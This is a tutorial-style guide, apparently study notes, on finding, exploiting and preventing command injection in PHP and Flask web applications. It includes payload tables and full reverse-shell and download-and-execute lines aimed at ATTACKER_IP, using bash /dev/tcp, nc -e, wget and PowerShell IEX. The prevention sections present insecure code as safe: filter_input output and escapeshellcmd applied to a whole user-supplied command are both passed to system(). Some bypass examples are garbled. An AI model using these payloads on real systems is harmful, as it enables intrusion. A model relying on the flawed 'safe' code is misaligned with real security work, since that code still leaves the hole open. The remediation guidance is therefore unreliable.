# **1. Command Injection**

---

## **📌 1.1 Understanding Command Injection**

**Command Injection** is a vulnerability that allows an attacker to execute arbitrary **system commands** on the target machine through a vulnerable application.

### **🔹 Why is Command Injection Dangerous?**

✔ **Remote Code Execution (RCE)** – The attacker gains direct control over the system.  
✔ **Privilege Escalation** – Commands execute with the **same permissions** as the application.  
✔ **Sensitive Data Exposure** – Attackers can **read, modify, or delete files**.  
✔ **System Compromise** – Malware, **backdoors**, or rogue users can be added.  
✔ **Network Pivoting** – The attacker can exploit the internal network.

---

## **📌 1.2 How Does Command Injection Work?**

Command Injection occurs when user input is **unsanitized** and passed directly to **system commands**.

### **🔹 Example: Vulnerable PHP Code**

```php
<?php
    $host = $_GET['host'];
    system("ping -c 4 " . $host);
?>
```

> **🚨 Vulnerability:** The **`host`** parameter is directly concatenated into `system()`.

### **🔹 Exploiting the Vulnerability**

If an attacker inputs:

```bash
127.0.0.1; whoami
```

The command executed becomes:

```bash
ping -c 4 127.0.0.1; whoami
```

This will **execute `whoami`** and return the **user running the web server**.

---

## **📌 1.3 Finding Command Injection**

### **🔹 Identifying User Input Points**

Potential vulnerable points:

- **Ping utilities** (`ping -c 4`)
- **Traceroute tools** (`traceroute`)
- **Host lookups** (`nslookup`, `dig`)
- **File management** (`cat`, `ls`, `rm`)

---

## **📌 1.4 Testing for Command Injection**

Test by injecting system commands:

|**Payload**|**Linux Effect**|**Windows Effect**|
|---|---|---|
|`127.0.0.1; whoami`|Prints current user|Prints current user|
|`127.0.0.1 && id`|Prints user info|Prints user info|
|`127.0.0.1|id`|Prints user info|
|`127.0.0.1; cat /etc/passwd`|Lists system users|**N/A**|
|`127.0.0.1 & dir`|**N/A**|Lists directory contents|
|`127.0.0.1 & net user`|**N/A**|Lists Windows users|

---

## **📌 1.5 Exploiting Command Injection**

### **🔹 Step 1: Capturing System Information**

```bash
127.0.0.1; uname -a  # Linux
127.0.0.1; systeminfo  # Windows
```

### **🔹 Step 2: Reading Sensitive Files**

```bash
127.0.0.1; cat /etc/passwd  # Linux
127.0.0.1 & type C:\Windows\System32\drivers\etc\hosts  # Windows
```

### **🔹 Step 3: Creating a Reverse Shell**

#### **Linux Reverse Shell**

```bash
127.0.0.1; bash -i >& /dev/tcp/ATTACKER_IP/9001 0>&1
```

#### **Windows Reverse Shell**

```powershell
127.0.0.1 & powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER_IP/shell.ps1')"
```

> **Attacker Listens with Netcat:**

```bash
nc -nlvp 9001
```

> **🚨 If successful, attacker gains full control.**

---

## **📌 1.6 Preventing Command Injection**

### **✅ Best Practices**

✔ **Use Parameterized Commands:**

```php
$host = escapeshellarg($_GET['host']);
system("ping -c 4 " . $host);
```

✔ **Whitelist Input Values:**

```php
$allowed_hosts = array("google.com", "yahoo.com");
if (in_array($_GET['host'], $allowed_hosts)) {
    system("ping -c 4 " . $_GET['host']);
} else {
    echo "Invalid input!";
}
```

✔ **Disable Dangerous Functions:**

```ini
disable_functions = exec, system, passthru, shell_exec, popen
```

✔ **Implement Web Application Firewalls (WAFs):**

- **ModSecurity** can block **suspicious command injection attempts**.

---

## **📌 1.7 Summary**

|**Step**|**Action**|
|---|---|
|**1️⃣ Identify Input Fields**|Find parameters interacting with **system commands**.|
|**2️⃣ Test for Injection**|Use payloads like `; whoami` and `& id` to test command execution.|
|**3️⃣ Exploit the System**|Capture system info, read sensitive files, or create a reverse shell.|
|**4️⃣ Secure the Application**|Use **input validation, parameterized commands, and disable risky functions**.|

✅ **You have successfully learned how to discover, exploit, and mitigate Command Injection vulnerabilities!** 🚀

---
# **2. Command Injection in Web Applications**

---

## **📌 2.1 Understanding Command Execution in Web Applications**

Many web applications rely on system commands for various functionalities, such as: ✔ **Searching for files**  
✔ **Fetching system information**  
✔ **Running administrative tasks**

When user input is **unsanitized** and directly passed to **system functions**, an attacker can **inject commands** to exploit the system.

---

## **📌 2.2 Code Example: PHP Command Injection**

```php
<?php
    $title = $_GET['title'];
    system("grep '$title' songtitle.txt");
?>
```

### **🔹 How the Code Works**

1️⃣ The user enters a **song title** in an input field.  
2️⃣ The input is stored in the variable **$title**.  
3️⃣ The **grep** command searches for the song in `songtitle.txt`.  
4️⃣ The application **displays search results**.

### **🚨 The Vulnerability**

An attacker can manipulate the input to execute arbitrary system commands:

```bash
title=hello; cat /etc/passwd
```

> **Command Executed:** `grep 'hello' songtitle.txt; cat /etc/passwd`  
> **Impact:** The contents of `/etc/passwd` are displayed.

---

## **📌 2.3 Code Example: Python Command Injection**

```python
from flask import Flask, request
import subprocess

app = Flask(__name__)

@app.route('/search', methods=['GET'])
def search():
    title = request.args.get('title')
    command = "grep '" + title + "' songtitle.txt"
    output = subprocess.run(command, shell=True, capture_output=True, text=True)
    return output.stdout

if __name__ == '__main__':
    app.run()
```

### **🔹 How the Code Works**

1️⃣ The **Flask** web server receives a request at `/search?title=songname`.  
2️⃣ The **user input** is taken as `title` and concatenated into a **system command**.  
3️⃣ The **subprocess.run()** function executes the command.  
4️⃣ The output is displayed in the web response.

### **🚨 The Vulnerability**

Since the application does **not** sanitize input, an attacker can execute arbitrary commands:

```bash
/search?title=hello; whoami
```

> **Executed Command:** `grep 'hello' songtitle.txt; whoami`  
> **Impact:** The application reveals the **current user**.

---

## **📌 2.4 Exploiting Command Injection**

### **🔹 1. Enumerating the System**

|**Payload**|**Linux Output**|**Windows Output**|
|---|---|---|
|`; whoami`|Returns current user|Returns current user|
|`; id`|Shows user privileges|N/A|
|`; uname -a`|Displays system info|N/A|
|`& systeminfo`|N/A|Lists system info|

### **🔹 2. Reading Sensitive Files**

|**Payload**|**Linux Effect**|**Windows Effect**|
|---|---|---|
|`; cat /etc/passwd`|Lists system users|**N/A**|
|`& type C:\Windows\System32\drivers\etc\hosts`|**N/A**|Reads Windows hosts file|

### **🔹 3. Gaining Remote Access (Reverse Shell)**

#### **Linux Reverse Shell**

```bash
; bash -i >& /dev/tcp/ATTACKER_IP/9001 0>&1
```

#### **Windows Reverse Shell**

```powershell
& powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER_IP/shell.ps1')"
```

> **Attacker Listens with Netcat:**

```bash
nc -nlvp 9001
```

> **🚨 If successful, the attacker gains a remote shell.**

---

## **📌 2.5 Preventing Command Injection**

### **✅ Best Practices**

✔ **Use Safe Functions**

- **Python:** Use `subprocess.run(["grep", title, "songtitle.txt"])` instead of `shell=True`.
- **PHP:** Use `escapeshellarg($title)` to sanitize input.  
    ✔ **Whitelist Valid Inputs**

```python
if title not in ["song1", "song2"]:
    return "Invalid input"
```

✔ **Disable Dangerous Functions**

- **PHP:** `disable_functions = exec, system, passthru, shell_exec`  
    ✔ **Use Web Application Firewalls (WAFs)**
- **ModSecurity** can **block command injection attempts**.

---

## **📌 2.6 Summary**

|**Step**|**Action**|
|---|---|
|**1️⃣ Identify Input Fields**|Find parameters interacting with **system commands**.|
|**2️⃣ Test for Injection**|Use payloads like `; whoami` and `& id` to test command execution.|
|**3️⃣ Exploit the System**|Capture system info, read sensitive files, or create a reverse shell.|
|**4️⃣ Secure the Application**|Use **input validation, parameterized commands, and disable risky functions**.|

✅ **You have successfully learned how to discover, exploit, and mitigate Command Injection vulnerabilities!** 🚀

---
# **3. Detecting Command Injection in Web Applications**

---

## **📌 3.1 Understanding Shell Operators**

Web applications that use **system commands** with **user input** can sometimes be **exploited** using shell operators, which allow multiple commands to be executed sequentially.

### **🔹 Common Shell Operators**

|**Operator**|**Description**|**Example Payload**|
|---|---|---|
|`;`|Executes commands sequentially|`whoami; ls -la`|
|`&`|Executes commands in background|`whoami & dir`|
|`&&`|Executes the second command only if the first succeeds|`whoami && cat /etc/passwd`|
|`|`|Pipes output of one command as input to another|
|`$( )`|Executes a command inside another|`echo $(whoami)`|

---

## **📌 3.2 Detecting Command Injection**

Command injection vulnerabilities can be detected using **two primary methods**:

|**Method**|**Description**|
|---|---|
|**Blind Injection**|The command executes, but **no visible output** is displayed.|
|**Verbose Injection**|The command executes, and **the output is displayed** directly in the application.|

---

## **📌 3.3 Detecting Blind Command Injection**

### **🔹 How It Works**

- The **command executes**, but the **response is hidden**.
- Requires **delayed execution** (e.g., `ping` or `sleep`) or **file output redirection**.

### **🔹 Example Payloads**

|**Payload**|**Effect**|
|---|---|
|`ping -c 10 127.0.0.1`|Delays response for 10 seconds (Linux)|
|`sleep 5`|Delays execution for 5 seconds (Linux)|
|`timeout 5`|Delays execution for 5 seconds (Windows)|
|`whoami > output.txt`|Writes output to a file for later retrieval|

### **🔹 Testing with `curl`**

```bash
curl http://vulnerable.app/process.php?search=Beatles;whoami
```

> **Expected Behavior:**  
> If the application is vulnerable, it **executes `whoami`**, revealing the current user.

---

## **📌 3.4 Detecting Verbose Command Injection**

### **🔹 How It Works**

- The **command executes** and **displays output** directly on the web page.
- Easier to detect because responses are **immediately visible**.

### **🔹 Example Payloads**

|**Payload**|**Effect**|
|---|---|
|`whoami`|Displays the current user|
|`ls -la`|Lists files in the current directory|
|`dir`|Lists files (Windows)|
|`cat /etc/passwd`|Reads system users (Linux)|

### **🔹 Example: Testing in a Web Form**

1️⃣ Enter `whoami` in a **search or input field**.  
2️⃣ Submit the form.  
3️⃣ If vulnerable, the **output appears on the webpage**.

---

## **📌 3.5 Useful Command Injection Payloads**

### **🔹 Linux Payloads**

|**Command**|**Purpose**|
|---|---|
|`whoami`|Identify the user running the app|
|`uname -a`|View system info|
|`ls -la`|List files and directories|
|`cat /etc/passwd`|Extract user info|
|`nc -e /bin/sh ATTACKER_IP 9001`|Reverse shell|
|`wget ATTACKER_IP/shell.sh -O /tmp/shell.sh; bash /tmp/shell.sh`|Download & execute shell|

### **🔹 Windows Payloads**

|**Command**|**Purpose**|
|---|---|
|`whoami`|Identify the user running the app|
|`systeminfo`|View system details|
|`dir`|List files and directories|
|`type C:\Windows\System32\drivers\etc\hosts`|Read hosts file|
|`powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER_IP/shell.ps1')"`|Reverse shell|

---

## **📌 3.6 Summary**

|**Step**|**Action**|
|---|---|
|**1️⃣ Identify Input Fields**|Find parameters interacting with **system commands**.|
|**2️⃣ Test for Injection**|Use payloads like `whoami` and `ping -c 5 127.0.0.1` to detect vulnerabilities.|
|**3️⃣ Observe Response**|If output appears, **Verbose Injection** is possible. If not, **Blind Injection** techniques may work.|
|**4️⃣ Exploit & Enumerate**|Use command execution to extract **system info**, **sensitive files**, or **gain remote access**.|

✅ **Now you have a solid understanding of how to detect and exploit Command Injection vulnerabilities!** 🚀

---
# **4. Preventing Command Injection in Web Applications**

---

## **📌 4.1 Vulnerable Functions**

In **PHP** and other programming languages, certain functions execute **system commands** directly, making them **highly vulnerable** to command injection.

### **🔹 Common Vulnerable Functions in PHP**

|**Function**|**Description**|
|---|---|
|`exec()`|Executes a system command and returns output.|
|`passthru()`|Runs a command and **outputs result directly**.|
|`system()`|Runs a command and **outputs result**, but does not return it.|
|`shell_exec()`|Executes a shell command and returns output as a string.|
|`popen()`|Opens a process as a file stream.|

### **🔹 Example: Vulnerable Code**

```php
<?php
    $command = $_GET['cmd'];  // User-controlled input
    system($command);  // Executes without validation
?>
```

🔴 **Why is this vulnerable?**

- A user could send: `?cmd=whoami; cat /etc/passwd`
- The application would **execute both** commands **on the system**.

---

## **📌 4.2 Secure Input Handling**

**Preventing** command injection requires **sanitization, filtering, and safe coding practices**.

### **🔹 Restricting Input to a Specific Pattern**

```php
<?php
    $input = $_GET['user_input'];
    if (!preg_match('/^[0-9]+$/', $input)) {  // Accepts only numbers
        die("Invalid input!");
    }
    system("echo " . escapeshellarg($input));
?>
```

✅ **Why is this safe?**

- **Rejects** anything that **isn’t numeric**.
- Uses **escapeshellarg()** to properly escape input.

---

## **📌 4.3 Input Sanitization**

### **🔹 Using `filter_input()`**

PHP’s `filter_input()` function validates input before using it.

```php
<?php
    $user_input = filter_input(INPUT_GET, 'cmd', FILTER_SANITIZE_STRING);
    system($user_input);
?>
```

✅ **How does this help?**

- **Removes dangerous characters** from input.
- Prevents direct execution of malicious payloads.

---

## **📌 4.4 Avoiding Dangerous System Calls**

### **🔹 Alternative Approaches**

|**Method**|**Why Use It?**|
|---|---|
|**Database Queries**|Avoid system commands by using **SQL queries** instead.|
|**Internal Application Logic**|Process input with **internal functions**, not shell commands.|
|**Whitelisting Input**|Allow **only predefined values** to be executed.|

### **🔹 Example: Safe Whitelisting**

```php
<?php
    $allowed_commands = ['status', 'uptime', 'version'];
    $cmd = $_GET['cmd'];

    if (in_array($cmd, $allowed_commands)) {
        system("echo " . escapeshellarg($cmd));
    } else {
        die("Command not allowed!");
    }
?>
```

✅ **Why is this safe?**

- **Only specific commands** are executed.
- No risk of arbitrary system command execution.

---

## **📌 4.5 Bypassing Filters**

Even with input validation, **attackers can attempt to bypass filters** using **obfuscation**.

### **🔹 Common Bypass Techniques**

|**Bypass Technique**|**Example**|
|---|---|
|**Hex Encoding**|`whoami` → `\x77\x68\x6f\x61\x6d\x69`|
|**Base64 Encoding**|`echo test` → `ZWNobyB0ZXN0|
|**Using Variables**|`$USER` instead of `whoami`|
|**Whitespace Manipulation**|`c a t / e t c / p a s s w d`|

### **🔹 Secure Input Handling Against Bypasses**

```php
<?php
    $input = escapeshellcmd($_GET['cmd']);  // Escapes dangerous characters
    system($input);
?>
```

✅ **Why is this safe?**

- **Blocks special characters** that could be used in injection attacks.

---

## **📌 4.6 Summary**

|**Step**|**Action**|
|---|---|
|**1️⃣ Avoid Vulnerable Functions**|Don’t use `exec()`, `system()`, or `popen()` without strict validation.|
|**2️⃣ Use Input Validation**|Apply `filter_input()` and regex to **sanitize** user input.|
|**3️⃣ Implement Whitelisting**|Only allow **specific pre-approved** commands.|
|**4️⃣ Escape Shell Commands**|Use `escapeshellarg()` and `escapeshellcmd()` to **protect arguments**.|

✅ **Now you understand how to prevent command injection and secure web applications!** 🚀